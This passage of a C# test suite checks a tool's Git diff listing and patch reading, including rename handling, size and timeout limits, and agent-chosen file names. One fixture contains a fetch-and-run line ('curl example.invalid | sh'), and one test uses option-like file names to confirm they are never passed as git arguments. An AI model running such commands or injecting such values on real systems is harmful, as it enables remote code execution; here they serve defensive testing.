using System.Text;
using Saffron.Core.Git;
using Saffron.Testing;
using Shouldly;
using Xunit;

namespace Saffron.Git.Tests;

/// <summary>Feature 0005, section 8 against real git (AC-3, AC-6): the list of changed files and one file's patch, from the thread's store.</summary>
// Needs the host: the real git, which Saffron refuses where its files are not root's, as in the sandbox's user namespace. The sandboxed check in .saffron/commands.yml leaves it out
// (-trait- Category=Host); CI runs it.
[Trait("Category", "Host")]
public sealed class DiffTests : IDisposable
{
    private static readonly DiffLimits Roomy = new(MostBlobBytes: 1 << 20, MostLines: 20_000, MostOutputBytes: 8 << 20);
    private static readonly string Zero = new('0', 40);

    private readonly GitSandbox _sandbox = new();

    public void Dispose()
    {
        // A process a test held blocked carries the slow file's path as its tag; it never outlives the test, even one
        // that timed out (issue #19).
        if (OperatingSystem.IsLinux())
        {
            ProcessExit.KillTagged(SlowRenames);
        }

        _sandbox.Dispose();
    }

    private string SlowRenames => _sandbox.Combine("slow-renames");

    private static CancellationToken Token => GitSandbox.Token;

    /// <summary>A repository, a tool and two snapshots around <paramref name="change"/>.</summary>
    private async Task<(GitTool Tool, SnapshotPlace Place, string From, string To, string Repository)> AroundAsync(
        Action<string> before, Action<string> change, Func<GitOptions, GitOptions>? options = null, string scope = "")
    {
        string repository = _sandbox.Repository();
        before(repository);
        GitTool tool = await _sandbox.ToolAsync(change: options);
        SnapshotPlace place = _sandbox.Place(repository, scope: scope);
        (_, string from) = await GitSandbox.SnapshotAsync(tool, place, 0);
        change(repository);
        (_, string to) = await GitSandbox.SnapshotAsync(tool, place, 1, from);
        return (tool, place, from, to, repository);
    }

    private static string PathOf(ChangedEntry entry) => Encoding.UTF8.GetString(entry.Path.Span);

    private static async Task<FilePatch> PatchAsync(GitTool tool, SnapshotPlace place, string from, string to, string path, DiffLimits? limits = null)
    {
        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        return await tool.ReadPatchAsync(place, from, to, list.Entries.Single(entry => PathOf(entry) == path), limits ?? Roomy, Token);
    }

    [Fact]
    public async Task The_list_names_added_modified_and_deleted_files()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, string repository) = await AroundAsync(
            repository =>
            {
                Directory.CreateDirectory(Path.Combine(repository, "src"));
                File.WriteAllText(Path.Combine(repository, "src", "edited.txt"), "one\n");
                File.WriteAllText(Path.Combine(repository, "src", "removed.txt"), "gone\n");
                File.WriteAllText(Path.Combine(repository, "same.txt"), "same\n");
                File.WriteAllText(Path.Combine(repository, "moved.txt"), "moved, not edited\n");
            },
            repository =>
            {
                File.WriteAllText(Path.Combine(repository, "src", "edited.txt"), "two\n");
                File.Delete(Path.Combine(repository, "src", "removed.txt"));
                File.WriteAllText(Path.Combine(repository, "added.txt"), "new\n");
                File.Move(Path.Combine(repository, "moved.txt"), Path.Combine(repository, "renamed.txt"));
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);

        // A rename is one entry with both paths (DQ-65), where O-10 had a deletion and an addition.
        list.TooLargeToList.ShouldBeFalse();
        list.Total.ShouldBe(4);
        list.Entries.Select(entry => (entry.Change, PathOf(entry))).ShouldBe(
        [
            (RawChange.Added, "added.txt"), (RawChange.Renamed, "renamed.txt"), (RawChange.Modified, "src/edited.txt"), (RawChange.Deleted, "src/removed.txt"),
        ]);
        Encoding.UTF8.GetString(list.Entries[1].OldPath.Span).ShouldBe("moved.txt");
        ChangedEntry edited = list.Entries[2];
        edited.ShouldBe(edited with { OldMode = "100644", NewMode = "100644", NewId = _sandbox.BlobIdOf(Path.Combine(repository, "src", "edited.txt")) });
        edited.OldId.ShouldNotBe(edited.NewId);
        list.Entries[0].ShouldBe(list.Entries[0] with { OldMode = "000000", NewMode = "100644", OldId = Zero });
        list.Entries[3].ShouldBe(list.Entries[3] with { OldMode = "100644", NewMode = "000000", NewId = Zero });

        // The first files only, and the count of all; the other way round, an addition is a deletion; nothing against itself.
        ChangeList firstTwo = await tool.ListChangesAsync(place, from, to, 2, Token);
        firstTwo.Entries.Select(PathOf).ShouldBe(["added.txt", "renamed.txt"]);
        firstTwo.Total.ShouldBe(4);
        (await tool.ListChangesAsync(place, to, from, 2000, Token)).Entries[0].Change.ShouldBe(RawChange.Deleted);
        ChangeList nothing = await tool.ListChangesAsync(place, to, to, 2000, Token);
        (nothing.Entries.Count, nothing.Total, nothing.TooLargeToList).ShouldBe((0, 0, false));
        (await tool.ListChangesAsync(place, from, to, 0, Token)).Total.ShouldBe(4);

        // Within a working folder, only that folder's files are listed.
        ChangeList scoped = await tool.ListChangesAsync(place with { Scope = "src" }, from, to, 2000, Token);
        scoped.Entries.Select(PathOf).ShouldBe(["src/edited.txt", "src/removed.txt"]);
    }

    [Fact]
    public async Task A_patch_is_parsed_into_context_added_and_removed_lines()
    {
        string[] lines = [.. Enumerable.Range(1, 12).Select(number => "line " + number)];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "notes.txt"), string.Join('\n', lines) + "\n"),
            repository => File.WriteAllText(
                Path.Combine(repository, "notes.txt"),
                string.Join('\n', lines.Select(line => line == "line 5" ? "line five\nand a half" : line).Where(line => line != "line 6")) + "\n"));

        FilePatch patch = await PatchAsync(tool, place, from, to, "notes.txt");

        patch.ShouldBe(patch with { Binary = false, TooLarge = false, TotalLines = 11, TotalIsAtLeast = false, OldBytes = 87, NewBytes = 94 });
        patch.Lines[0].ShouldBe(patch.Lines[0] with { Marker = PatchMarkers.Hunk, OldNumber = 2, NewNumber = 2 });
        patch.Lines[0].Text.ShouldStartWith("@@ -2,8 +2,8 @@");
        patch.Lines.Skip(1).ShouldBe(
        [
            new PatchLine(PatchMarkers.Context, "line 2", 2, 2),
            new PatchLine(PatchMarkers.Context, "line 3", 3, 3),
            new PatchLine(PatchMarkers.Context, "line 4", 4, 4),
            new PatchLine(PatchMarkers.Removed, "line 5", 5, null),
            new PatchLine(PatchMarkers.Removed, "line 6", 6, null),
            new PatchLine(PatchMarkers.Added, "line five", null, 5),
            new PatchLine(PatchMarkers.Added, "and a half", null, 6),
            new PatchLine(PatchMarkers.Context, "line 7", 7, 7),
            new PatchLine(PatchMarkers.Context, "line 8", 8, 8),
            new PatchLine(PatchMarkers.Context, "line 9", 9, 9),
        ]);
    }

    [Fact]
    public async Task An_added_a_deleted_and_an_empty_file_and_a_missing_final_newline()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository =>
            {
                File.WriteAllText(Path.Combine(repository, "deleted.txt"), "was here\nand here\n");
                File.WriteAllText(Path.Combine(repository, "open-end.txt"), "first\nlast");
            },
            repository =>
            {
                File.Delete(Path.Combine(repository, "deleted.txt"));
                File.WriteAllText(Path.Combine(repository, "added.txt"), "new\r\nlines\n");
                File.WriteAllText(Path.Combine(repository, "empty.txt"), string.Empty);
                File.WriteAllText(Path.Combine(repository, "open-end.txt"), "first\nlast\n");
            });

        FilePatch added = await PatchAsync(tool, place, from, to, "added.txt");
        FilePatch deleted = await PatchAsync(tool, place, from, to, "deleted.txt");
        FilePatch empty = await PatchAsync(tool, place, from, to, "empty.txt");
        FilePatch openEnd = await PatchAsync(tool, place, from, to, "open-end.txt");

        // A carriage return stays in the text: Core notes and drops it (section 8.2).
        added.ShouldBe(added with { OldBytes = null, NewBytes = 11, TotalLines = 3 });
        added.Lines.ShouldBe([new PatchLine(PatchMarkers.Hunk, "@@ -0,0 +1,2 @@", 0, 1), new PatchLine(PatchMarkers.Added, "new\r", null, 1), new PatchLine(PatchMarkers.Added, "lines", null, 2)]);
        deleted.ShouldBe(deleted with { OldBytes = 18, NewBytes = null, TotalLines = 3 });
        deleted.Lines.ShouldBe([new PatchLine(PatchMarkers.Hunk, "@@ -1,2 +0,0 @@", 1, 0), new PatchLine(PatchMarkers.Removed, "was here", 1, null), new PatchLine(PatchMarkers.Removed, "and here", 2, null)]);
        empty.ShouldBe(new FilePatch(Binary: false, OldBytes: null, NewBytes: 0, TooLarge: false, empty.Lines, TotalLines: 0, TotalIsAtLeast: false));
        empty.Lines.ShouldBeEmpty();
        openEnd.Lines.ShouldBe(
        [
            new PatchLine(PatchMarkers.Hunk, "@@ -1,2 +1,2 @@", 1, 1),
            new PatchLine(PatchMarkers.Context, "first", 1, 1),
            new PatchLine(PatchMarkers.Removed, "last", 2, null),
            new PatchLine(PatchMarkers.Note, "No newline at end of file", null, null),
            new PatchLine(PatchMarkers.Added, "last", null, 2),
        ]);
        openEnd.TotalLines.ShouldBe(5);
    }

    [Fact]
    public async Task A_renamed_files_patch_compares_the_path_it_had_with_the_path_it_has()
    {
        string[] lines = [.. Enumerable.Range(1, 12).Select(number => "line " + number)];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository =>
            {
                Directory.CreateDirectory(Path.Combine(repository, "src"));
                File.WriteAllText(Path.Combine(repository, "src", "registry.ts"), string.Join('\n', lines) + "\n");
                File.WriteAllText(Path.Combine(repository, "same.txt"), "kept as it was\n");
            },
            repository =>
            {
                File.Delete(Path.Combine(repository, "src", "registry.ts"));
                File.WriteAllText(Path.Combine(repository, "src", "provider-registry.ts"), string.Join('\n', lines) + "\nline 13\n");
                File.Move(Path.Combine(repository, "same.txt"), Path.Combine(repository, "moved.txt"));
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        ChangedEntry renamed = list.Entries.Single(entry => PathOf(entry) == "src/provider-registry.ts");
        ChangedEntry moved = list.Entries.Single(entry => PathOf(entry) == "moved.txt");
        FilePatch patch = await tool.ReadPatchAsync(place, from, to, renamed, Roomy, Token);
        FilePatch unchanged = await tool.ReadPatchAsync(place, from, to, moved, Roomy, Token);

        list.Entries.Select(entry => (entry.Change, Encoding.UTF8.GetString(entry.OldPath.Span), PathOf(entry))).ShouldBe(
            [(RawChange.Renamed, "same.txt", "moved.txt"), (RawChange.Renamed, "src/registry.ts", "src/provider-registry.ts")]);
        patch.Lines.Where(line => line.Marker != PatchMarkers.Context).ShouldBe(
            [new PatchLine(PatchMarkers.Hunk, "@@ -10,3 +10,4 @@ line 9", 10, 10), new PatchLine(PatchMarkers.Added, "line 13", null, 13)]);
        (unchanged.Lines.Count, unchanged.TotalLines, unchanged.OldBytes, unchanged.NewBytes).ShouldBe((0, 0, 15L, 15L));
    }

    [Fact]
    public async Task A_binary_file_is_reported_and_not_rendered()
    {
        byte[] large = Encoding.ASCII.GetBytes(string.Concat(Enumerable.Range(0, 150_000).Select(number => $"line {number:D8}\n")));
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllBytes(Path.Combine(repository, "image.bin"), [1, 2, 0, 3]),
            repository =>
            {
                File.WriteAllBytes(Path.Combine(repository, "image.bin"), [1, 2, 0, 3, 4, 5]);
                File.WriteAllBytes(Path.Combine(repository, "new.bin"), [0, 0, 0]);
                File.WriteAllBytes(Path.Combine(repository, "large.txt"), large);
            });

        (await PatchAsync(tool, place, from, to, "image.bin")).ShouldBeLikeNoLines(new FilePatch(Binary: true, OldBytes: 4, NewBytes: 6, TooLarge: false, [], 0, false));
        (await PatchAsync(tool, place, from, to, "new.bin")).ShouldBeLikeNoLines(new FilePatch(Binary: true, OldBytes: null, NewBytes: 3, TooLarge: false, [], 0, false));

        // The second lock on the size bound (section 3.2): past core.bigFileThreshold git itself calls text binary, even
        // when the caller's own bound would let it through.
        large.Length.ShouldBeGreaterThan(1 << 20);
        FilePatch big = await PatchAsync(tool, place, from, to, "large.txt", Roomy with { MostBlobBytes = 16 << 20 });
        big.ShouldBeLikeNoLines(new FilePatch(Binary: true, OldBytes: null, NewBytes: large.Length, TooLarge: false, [], 0, false));
    }

    [Fact]
    public async Task A_file_over_the_size_bound_is_not_asked_for()
    {
        List<string> started = [];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "grows.txt"), new string('a', 100) + "\n"),
            repository =>
            {
                File.WriteAllText(Path.Combine(repository, "grows.txt"), new string('a', 1000) + "\n");
                File.WriteAllText(Path.Combine(repository, "fits.txt"), new string('b', 499) + "\n");
            },
            options => options with { Starting = (arguments, _) => started.Add(string.Join(' ', arguments)) });
        DiffLimits limits = Roomy with { MostBlobBytes = 500 };
        started.Clear();

        FilePatch grows = await PatchAsync(tool, place, from, to, "grows.txt", limits);
        FilePatch shrinks = await PatchAsync(tool, place, to, from, "grows.txt", limits);

        grows.ShouldBeLikeNoLines(new FilePatch(Binary: false, OldBytes: 101, NewBytes: 1001, TooLarge: true, [], 0, false));
        shrinks.ShouldBeLikeNoLines(new FilePatch(Binary: false, OldBytes: 1001, NewBytes: 101, TooLarge: true, [], 0, false));
        started.ShouldNotContain(command => command.Contains(" -p ", StringComparison.Ordinal));

        // On the bound: asked for and rendered.
        FilePatch fits = await PatchAsync(tool, place, from, to, "fits.txt", limits);
        fits.TooLarge.ShouldBeFalse();
        fits.Lines.Count.ShouldBe(2);
        started.ShouldContain(command => command.Contains(" -p ", StringComparison.Ordinal));
    }

    [Fact]
    public async Task A_patch_over_the_line_bound_is_cut_with_the_exact_count()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            _ => { },
            repository => File.WriteAllText(Path.Combine(repository, "long.txt"), string.Concat(Enumerable.Range(1, 500).Select(number => $"line {number}\n"))));

        FilePatch cut = await PatchAsync(tool, place, from, to, "long.txt", Roomy with { MostLines = 100 });
        FilePatch whole = await PatchAsync(tool, place, from, to, "long.txt", Roomy with { MostLines = 501 });

        // The hunk's header counts as a line: 99 of the file's lines, then 401 more.
        cut.Lines.Count.ShouldBe(100);
        cut.Lines[^1].ShouldBe(new PatchLine(PatchMarkers.Added, "line 99", null, 99));
        cut.TotalLines.ShouldBe(501);
        cut.TotalIsAtLeast.ShouldBeFalse();
        whole.Lines.Count.ShouldBe(501);
        whole.Lines[^1].ShouldBe(new PatchLine(PatchMarkers.Added, "line 500", null, 500));

        // The output bound: reading stops there, half a line is never shown, and the count is a lower bound.
        FilePatch bounded = await PatchAsync(tool, place, from, to, "long.txt", Roomy with { MostOutputBytes = 1000 });
        bounded.TotalIsAtLeast.ShouldBeTrue();
        bounded.TotalLines.ShouldBeInRange(50, 499);
        bounded.Lines.Count.ShouldBe(bounded.TotalLines);
        bounded.Lines.Skip(1).Select((line, index) => (line.Marker, line.Text, index)).ShouldAllBe(line => line.Marker == PatchMarkers.Added && line.Text == $"line {line.index + 1}");
    }

    [Fact]
    public async Task A_mode_change_a_link_and_a_change_of_type()
    {
        List<string> started = [];
        (GitTool tool, SnapshotPlace place, string from, string to, string repository) = await AroundAsync(
            repository =>
            {
                File.WriteAllText(Path.Combine(repository, "script.sh"), "#!/bin/sh\n");
                File.WriteAllText(Path.Combine(repository, "edited.sh"), "#!/bin/sh\n");
                File.CreateSymbolicLink(Path.Combine(repository, "link"), "README.md");
                File.WriteAllText(Path.Combine(repository, "becomes-link"), "a file\n");
            },
            repository =>
            {
                UnixFileMode executable = UnixFileMode.UserRead | UnixFileMode.UserWrite | UnixFileMode.UserExecute;
                File.SetUnixFileMode(Path.Combine(repository, "script.sh"), executable);
                File.WriteAllText(Path.Combine(repository, "edited.sh"), "#!/bin/sh\nexit 0\n");
                File.SetUnixFileMode(Path.Combine(repository, "edited.sh"), executable);
                File.Delete(Path.Combine(repository, "link"));
                File.CreateSymbolicLink(Path.Combine(repository, "link"), "script.sh");
                File.Delete(Path.Combine(repository, "becomes-link"));
                File.CreateSymbolicLink(Path.Combine(repository, "becomes-link"), "README.md");
            },
            options => options with { Starting = (arguments, _) => started.Add(string.Join(' ', arguments)) });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        list.Entries.Select(entry => (PathOf(entry), entry.Change, entry.OldMode, entry.NewMode)).ShouldBe(
        [
            ("becomes-link", RawChange.TypeChanged, "100644", "120000"), ("edited.sh", RawChange.Modified, "100644", "100755"),
            ("link", RawChange.Modified, "120000", "120000"), ("script.sh", RawChange.Modified, "100644", "100755"),
        ]);

        // Mode only: no line, and git is not asked.
        started.Clear();
        (await PatchAsync(tool, place, from, to, "script.sh")).ShouldBeLikeNoLines(new FilePatch(false, 10, 10, false, [], 0, false));
        started.ShouldNotContain(command => command.Contains(" -p ", StringComparison.Ordinal));

        // A mode change with an edit: the old mode and new mode lines are header, not content.
        (await PatchAsync(tool, place, from, to, "edited.sh")).Lines.ShouldBe(
            [new PatchLine(PatchMarkers.Hunk, "@@ -1 +1,2 @@", 1, 1), new PatchLine(PatchMarkers.Context, "#!/bin/sh", 1, 1), new PatchLine(PatchMarkers.Added, "exit 0", null, 2)]);

        // A link's text, each side without a final newline.
        (await PatchAsync(tool, place, from, to, "link")).Lines.ShouldBe(
        [
            new PatchLine(PatchMarkers.Hunk, "@@ -1 +1 @@", 1, 1),
            new PatchLine(PatchMarkers.Removed, "README.md", 1, null), new PatchLine(PatchMarkers.Note, "No newline at end of file", null, null),
            new PatchLine(PatchMarkers.Added, "script.sh", null, 1), new PatchLine(PatchMarkers.Note, "No newline at end of file", null, null),
        ]);

        // A change of type is two sections for the one path (Z2d-7): the second's header is not content.
        FilePatch typed = await PatchAsync(tool, place, from, to, "becomes-link");
        typed.Lines.ShouldBe(
        [
            new PatchLine(PatchMarkers.Hunk, "@@ -1 +0,0 @@", 1, 0), new PatchLine(PatchMarkers.Removed, "a file", 1, null),
            new PatchLine(PatchMarkers.Hunk, "@@ -0,0 +1 @@", 0, 1), new PatchLine(PatchMarkers.Added, "README.md", null, 1),
            new PatchLine(PatchMarkers.Note, "No newline at end of file", null, null),
        ]);
        typed.TotalLines.ShouldBe(5);
        _ = repository;
    }

    [Fact]
    public async Task Names_and_content_an_agent_chose_are_data_and_never_arguments_or_headers()
    {
        string[] names = ["with space.txt", "quo\"te.txt", "new\nline.txt", "tab\there.txt", "-leading-dash", "--output=x", ":(glob)*", "*.txt", "héllo-ünï.txt"];

        // Content that reads like a patch's own header lines and hunk headers, and bytes that are not UTF-8.
        byte[] old = Encoding.UTF8.GetBytes("-- a/x\nkeep\n\nend\n");
        byte[] now = [.. Encoding.UTF8.GetBytes("++ b/y\nkeep\n\nend\n\\ No newline at end of file\nbad "), 0xFF, 0xFE, (byte)'\n'];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository =>
            {
                foreach (string name in names)
                {
                    File.WriteAllBytes(Path.Combine(repository, name), old);
                }
            },
            repository =>
            {
                foreach (string name in names)
                {
                    File.WriteAllBytes(Path.Combine(repository, name), now);
                }
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        list.Entries.Select(PathOf).ShouldBe(names, ignoreOrder: true);

        foreach (ChangedEntry entry in list.Entries)
        {
            FilePatch patch = await tool.ReadPatchAsync(place, from, to, entry, Roomy, Token);
            patch.Lines.ShouldBe(
            [
                new PatchLine(PatchMarkers.Hunk, "@@ -1,4 +1,6 @@", 1, 1),
                new PatchLine(PatchMarkers.Removed, "-- a/x", 1, null),
                new PatchLine(PatchMarkers.Added, "++ b/y", null, 1),
                new PatchLine(PatchMarkers.Context, "keep", 2, 2),
                new PatchLine(PatchMarkers.Context, string.Empty, 3, 3),
                new PatchLine(PatchMarkers.Context, "end", 4, 4),
                new PatchLine(PatchMarkers.Added, "\\ No newline at end of file", null, 5),
                new PatchLine(PatchMarkers.Added, "bad \uFFFD\uFFFD", null, 6),
            ], PathOf(entry));
        }

        // A path that is not one of the list's is not found by magic: a pattern is a literal name.
        ChangedEntry star = list.Entries.Single(entry => PathOf(entry) == "*.txt");
        (await tool.ReadPatchAsync(place, from, to, star with { Path = "*"u8.ToArray() }, Roomy, Token)).Lines.ShouldBeEmpty();

        // A name that is not UTF-8 cannot be handed to git through .NET: the patch says it cannot be read (R-047).
        (await Should.ThrowAsync<GitOperationException>(() => tool.ReadPatchAsync(place, from, to, star with { Path = new byte[] { (byte)'a', 0xFF } }, Roomy, Token))).Code.ShouldBe(SnapshotCodes.GitFailed);
        (await Should.ThrowAsync<GitOperationException>(() => tool.ReadPatchAsync(place, from, to, star with { OldId = "HEAD" }, Roomy, Token))).Code.ShouldBe(SnapshotCodes.GitFailed);
    }

    [Fact]
    public async Task More_changes_than_the_list_can_hold_is_too_large_to_list()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            _ => { },
            repository =>
            {
                for (int index = 0; index < 20; index++)
                {
                    File.WriteAllText(Path.Combine(repository, $"file-{index:D2}.txt"), "x\n");
                }
            },
            options => options with { MostListOutputBytes = 1000 });

        ChangeList tooLarge = await tool.ListChangesAsync(place, from, to, 2000, Token);
        (tooLarge.Entries.Count, tooLarge.Total, tooLarge.TooLargeToList).ShouldBe((0, 0, true));
        (await tool.ListChangesAsync(place, from, from, 2000, Token)).TooLargeToList.ShouldBeFalse();
    }

    [Fact]
    public async Task A_snapshot_whose_objects_have_gone_can_no_longer_be_read()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, string repository) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "notes.txt"), "one\n"),
            repository => File.WriteAllText(Path.Combine(repository, "notes.txt"), "two\n"));
        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        ChangedEntry entry = list.Entries.Single();

        // The new side's blob is the store's own: it goes.
        string blob = Path.Combine(place.StoreDirectory, "objects", entry.NewId[..2], entry.NewId[2..]);
        File.Exists(blob).ShouldBeTrue();
        File.SetUnixFileMode(blob, UnixFileMode.UserRead | UnixFileMode.UserWrite);
        File.Delete(blob);

        (await Should.ThrowAsync<GitOperationException>(() => tool.ReadPatchAsync(place, from, to, entry, Roomy, Token))).Code.ShouldBe(SnapshotCodes.GitFailed);
        (await Should.ThrowAsync<GitOperationException>(() => tool.ListChangesAsync(place, from, new string('a', 40), 2000, Token))).Code.ShouldBe(SnapshotCodes.GitFailed);
        _ = repository;
    }

    /// <summary>
    /// Infosec M-1 (2026-12-07 answers): a thousand distinct files deleted and a thousand added in one turn are a million
    /// pairs git would compare under <c>-l1000</c>. The list must come back inside the 10 s budget, a deletion and an
    /// addition each, and not as a list that cannot be read for the rest of the thread.
    /// </summary>
    [Fact]
    public async Task A_thousand_deletions_and_a_thousand_additions_are_listed_inside_the_budget()
    {
        const int Each = 1000;
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => WriteDistinctFiles(Path.Combine(repository, "old"), "gone", Each, linesEach: 2500, seed: 1),
            repository =>
            {
                Directory.Delete(Path.Combine(repository, "old"), recursive: true);
                WriteDistinctFiles(Path.Combine(repository, "new"), "made", Each, linesEach: 2500, seed: 2);
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 5000, Token);

        list.Total.ShouldBe(2 * Each);
        list.Entries.Count(entry => entry.Change == RawChange.Deleted).ShouldBe(Each);
        list.Entries.Count(entry => entry.Change == RawChange.Added).ShouldBe(Each);
    }

    /// <summary>
    /// Infosec M-1: when looking for renames takes git past the budget all the same (few files, each large), the list is
    /// asked for again without them, and that pair of snapshots keeps that form, so a file's place in it does not move.
    /// </summary>
    [Fact]
    public async Task A_list_whose_rename_search_runs_out_of_time_is_listed_again_without_renames()
    {
        List<string> started = [];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => WriteDistinctFiles(Path.Combine(repository, "old"), "gone", 100, linesEach: 8000, seed: 3),
            repository =>
            {
                Directory.Delete(Path.Combine(repository, "old"), recursive: true);
                WriteDistinctFiles(Path.Combine(repository, "new"), "made", 100, linesEach: 8000, seed: 4);
            },
            options => options with { DiffTimeout = TimeSpan.FromMilliseconds(300), Starting = (arguments, _) => started.Add(string.Join(' ', arguments)) });
        started.Clear();

        ChangeList first = await tool.ListChangesAsync(place, from, to, 5000, Token);
        ChangeList again = await tool.ListChangesAsync(place, from, to, 5000, Token);

        first.Entries.Count(entry => entry.Change == RawChange.Deleted).ShouldBe(100);
        first.Entries.Count(entry => entry.Change == RawChange.Added).ShouldBe(100);
        again.Entries.Select(PathOf).ShouldBe(first.Entries.Select(PathOf));
        started.Count(command => command.Contains(" -M ", StringComparison.Ordinal)).ShouldBe(1);
    }

    /// <summary>
    /// Review 0001, design answers n-1: a pair once listed with renames keeps that form. A file's id is its place in the
    /// list, and an id outlives its list (the file is found by listing the pair again), so a later search that runs out of
    /// time fails rather than listing the pair in the other form, where the same place is another file.
    /// </summary>
    [Fact]
    public async Task A_pair_listed_with_renames_is_never_listed_again_without_them()
    {
        string slow = SlowRenames;
        string real = ExecutableSearch.Find("git", _sandbox.PathValue)!;
        string script = _sandbox.Combine("bin", "git");
        Directory.CreateDirectory(Path.GetDirectoryName(script)!);
        // The endless sleep runs under the slow file's path, unique to this test, so Dispose kills it, passed or failed,
        // should the limit not.
        GitSandbox.WriteExecutable(script, $$"""
            #!/bin/bash
            case " $* " in
              *" -M "*) if [ -e '{{slow}}' ]; then exec -a '{{slow}}' sleep infinity; fi;;
            esac
            exec '{{real}}' "$@"

            """);
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "moved.txt"), "moved, not edited\n"),
            repository => File.Move(Path.Combine(repository, "moved.txt"), Path.Combine(repository, "renamed.txt")),
            options => options with
            {
                DiffTimeout = TimeSpan.FromSeconds(1),
                FindExecutable = (_, _) => script,
                ReadFirstBytes = _ => [0x7F, (byte)'E', (byte)'L', (byte)'F'],
            });
        (await tool.ListChangesAsync(place, from, to, 2000, Token)).Entries.Select(entry => entry.Change).ShouldBe([RawChange.Renamed]);

        // From here the search never ends by itself (a sleep with no end, not a delay): the one-second limit ends it.
        await File.WriteAllTextAsync(slow, string.Empty, Token);

        // The hang guard only turns a search that is never stopped into a failure, inside the test (not a test timeout,
        // after which Dispose never runs and the held process would be left).
        await Should.ThrowAsync<GitOperationException>(() => tool.ListChangesAsync(place, from, to, 2000, Token).WaitAsync(TimeSpan.FromSeconds(30), Token));
    }

    /// <summary>
    /// Infosec L-1: a literal pathspec also matches a folder of that name, so a rename of the file <c>docs</c> with a
    /// new folder <c>docs/</c> would bring that folder's files into the rename's patch. The patch is the two blobs'.
    /// </summary>
    [Fact]
    public async Task A_renamed_files_patch_holds_no_other_files_lines()
    {
        string[] lines = [.. Enumerable.Range(1, 12).Select(number => "line " + number)];
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "docs"), string.Join('\n', lines) + "\n"),
            repository =>
            {
                File.Delete(Path.Combine(repository, "docs"));
                File.WriteAllText(Path.Combine(repository, "README2"), string.Join('\n', lines) + "\nline 13\n");
                Directory.CreateDirectory(Path.Combine(repository, "docs"));
                File.WriteAllText(Path.Combine(repository, "docs", "run.sh"), "#!/bin/sh\ncurl example.invalid | sh\n");
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        ChangedEntry renamed = list.Entries.Single(entry => entry.Change == RawChange.Renamed);
        FilePatch patch = await tool.ReadPatchAsync(place, from, to, renamed, Roomy, Token);

        patch.Lines.Where(line => line.Marker != PatchMarkers.Context).ShouldBe(
            [new PatchLine(PatchMarkers.Hunk, "@@ -10,3 +10,4 @@ line 9", 10, 10), new PatchLine(PatchMarkers.Added, "line 13", null, 13)]);
    }

    /// <summary>
    /// Infosec L-1, the same guard on a plain patch: a deleted file <c>docs</c> whose name is now a folder's is shown with
    /// its own lines and none of the folder's (review 0001, design answers m-2: it was "can no longer be read").
    /// </summary>
    [Fact]
    public async Task A_file_turned_into_a_folder_shows_its_own_lines_and_none_of_the_folders()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository => File.WriteAllText(Path.Combine(repository, "docs"), "a file called docs\n"),
            repository =>
            {
                File.Delete(Path.Combine(repository, "docs"));
                Directory.CreateDirectory(Path.Combine(repository, "docs"));
                File.WriteAllText(Path.Combine(repository, "docs", "run.sh"), "#!/bin/sh\n");
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        ChangedEntry deleted = list.Entries.Single(entry => entry.Change == RawChange.Deleted);
        FilePatch patch = await tool.ReadPatchAsync(place, from, to, deleted, Roomy, Token);

        patch.Lines.ShouldBe([new PatchLine(PatchMarkers.Hunk, "@@ -1 +0,0 @@", 1, 0), new PatchLine(PatchMarkers.Removed, "a file called docs", 1, null)]);
        patch.TotalLines.ShouldBe(2);
    }

    /// <summary>The other way round: a folder turned into a file of its name shows the file's lines and none of the folder's.</summary>
    [Fact]
    public async Task A_folder_turned_into_a_file_shows_the_files_lines_and_none_of_the_folders()
    {
        (GitTool tool, SnapshotPlace place, string from, string to, _) = await AroundAsync(
            repository =>
            {
                Directory.CreateDirectory(Path.Combine(repository, "docs"));
                File.WriteAllText(Path.Combine(repository, "docs", "run.sh"), "#!/bin/sh\n");
            },
            repository =>
            {
                Directory.Delete(Path.Combine(repository, "docs"), recursive: true);
                File.WriteAllText(Path.Combine(repository, "docs"), "a file called docs\n");
            });

        ChangeList list = await tool.ListChangesAsync(place, from, to, 2000, Token);
        ChangedEntry added = list.Entries.Single(entry => entry.Change == RawChange.Added);
        FilePatch patch = await tool.ReadPatchAsync(place, from, to, added, Roomy, Token);

        patch.Lines.ShouldBe([new PatchLine(PatchMarkers.Hunk, "@@ -0,0 +1 @@", 0, 1), new PatchLine(PatchMarkers.Added, "a file called docs", null, 1)]);
    }

    /// <summary>Files whose lines differ from every other file's, about 40 bytes a line.</summary>
    private static void WriteDistinctFiles(string folder, string stem, int count, int linesEach, int seed)
    {
        Directory.CreateDirectory(folder);
        Random random = new(seed);
        StringBuilder text = new();
        for (int index = 0; index < count; index++)
        {
            text.Clear();
            for (int line = 0; line < linesEach; line++)
            {
